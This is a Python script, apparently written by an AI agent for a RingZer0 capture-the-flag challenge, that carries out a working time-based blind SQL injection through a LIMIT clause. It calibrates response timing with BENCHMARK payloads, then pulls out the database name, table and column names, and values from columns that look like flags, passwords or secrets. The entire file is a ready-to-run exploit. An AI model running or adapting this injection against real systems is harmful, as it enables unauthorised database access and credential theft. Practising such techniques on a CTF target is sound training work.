#!/usr/bin/env python3
import re
import string
import time
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10189/clients.php?max="
PREFIX = "1,1 PROCEDURE analyse((select extractvalue(rand(),concat(0x3a,(IF("
SUFFIX = ",BENCHMARK(5000000,SHA1(1)),1))))),1)"


class Oracle:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers["User-Agent"] = "codex-ctf-limit-blind"
        self.fast_samples = []
        self.slow_samples = []
        self.threshold = 1.5

    def timed(self, condition):
        payload = PREFIX + condition + SUFFIX
        url = BASE + quote(payload, safe="")
        start = time.time()
        r = self.session.get(url, timeout=15)
        elapsed = time.time() - start
        return elapsed, r.status_code, len(r.content)

    def calibrate(self):
        print("[*] calibrating")
        for cond, bucket in [("1=2", self.fast_samples), ("1=1", self.slow_samples)]:
            for _ in range(4):
                elapsed, status, length = self.timed(cond)
                bucket.append(elapsed)
                print(f"  {cond}: {elapsed:.3f}s status={status} len={length}")
        fast = sorted(self.fast_samples)[len(self.fast_samples) // 2]
        slow = sorted(self.slow_samples)[len(self.slow_samples) // 2]
        self.threshold = (fast + slow) / 2
        print(f"[*] threshold={self.threshold:.3f}s fast_med={fast:.3f}s slow_med={slow:.3f}s")

    def check(self, condition, retries=2):
        timings = []
        for _ in range(retries):
            elapsed, status, length = self.timed(condition)
            timings.append(elapsed)
            if elapsed > self.threshold:
                print(f"[T] {condition} -> {elapsed:.3f}s")
                return True
        print(f"[F] {condition} -> {[round(t,3) for t in timings]}")
        return False


def sql_lit(s):
    return "0x" + s.encode().hex()


def extract_string(oracle, expr, max_len=128, alphabet=None):
    if alphabet is None:
        alphabet = string.ascii_letters + string.digits + "_{}-@$.:/ "
    out = ""
    for pos in range(1, max_len + 1):
        found = None
        for ch in alphabet:
            cond = f"ASCII(SUBSTR(({expr}),{pos},1))={ord(ch)}"
            if oracle.check(cond):
                out += ch
                found = ch
                print(f"[*] {expr}[{pos}] = {ch!r}; so far={out!r}")
                break
        if found is None:
            if oracle.check(f"LENGTH(({expr}))<{pos}"):
                return out
            print(f"[!] alphabet miss at pos {pos}; trying printable scan")
            for code in range(32, 127):
                cond = f"ASCII(SUBSTR(({expr}),{pos},1))={code}"
                if oracle.check(cond):
                    out += chr(code)
                    found = chr(code)
                    print(f"[*] {expr}[{pos}] = {found!r}; so far={out!r}")
                    break
            if found is None:
                raise RuntimeError(f"could not extract position {pos} for {expr}; so far={out!r}")
    return out


def extract_int(oracle, expr, low=0, high=256):
    while low < high:
        mid = (low + high) // 2
        if oracle.check(f"(({expr})>{mid})"):
            low = mid + 1
        else:
            high = mid
    return low


def main():
    oracle = Oracle()
    oracle.calibrate()
    db = extract_string(oracle, "database()", max_len=64, alphabet=string.ascii_letters + string.digits + "_")
    print(f"[+] database={db}")

    table_count_expr = f"SELECT COUNT(*) FROM information_schema.tables WHERE table_schema={sql_lit(db)}"
    table_count = extract_int(oracle, table_count_expr, 0, 32)
    print(f"[+] table_count={table_count}")

    tables = []
    for i in range(table_count):
        expr = f"SELECT table_name FROM information_schema.tables WHERE table_schema={sql_lit(db)} LIMIT {i},1"
        name = extract_string(oracle, expr, max_len=64, alphabet=string.ascii_letters + string.digits + "_")
        tables.append(name)
        print(f"[+] table[{i}]={name}")

    for table in tables:
        count_expr = f"SELECT COUNT(*) FROM information_schema.columns WHERE table_schema={sql_lit(db)} AND table_name={sql_lit(table)}"
        col_count = extract_int(oracle, count_expr, 0, 32)
        print(f"[+] columns {table}: count={col_count}")
        cols = []
        for i in range(col_count):
            expr = f"SELECT column_name FROM information_schema.columns WHERE table_schema={sql_lit(db)} AND table_name={sql_lit(table)} LIMIT {i},1"
            col = extract_string(oracle, expr, max_len=64, alphabet=string.ascii_letters + string.digits + "_")
            cols.append(col)
            print(f"[+] column {table}[{i}]={col}")
        if any(re.search(r"flag|key|pass|secret", c, re.I) for c in cols) or re.search(r"flag|key|secret", table, re.I):
            row_count = extract_int(oracle, f"SELECT COUNT(*) FROM `{table}`", 0, 64)
            print(f"[+] candidate table {table} rows={row_count} cols={cols}")
            for col in cols:
                if re.search(r"flag|key|pass|secret|value", col, re.I):
                    for i in range(row_count):
                        expr = f"SELECT `{col}` FROM `{table}` LIMIT {i},1"
                        val = extract_string(oracle, expr, max_len=128)
                        print(f"[+] VALUE {table}.{col}[{i}]={val}")


if __name__ == "__main__":
    main()
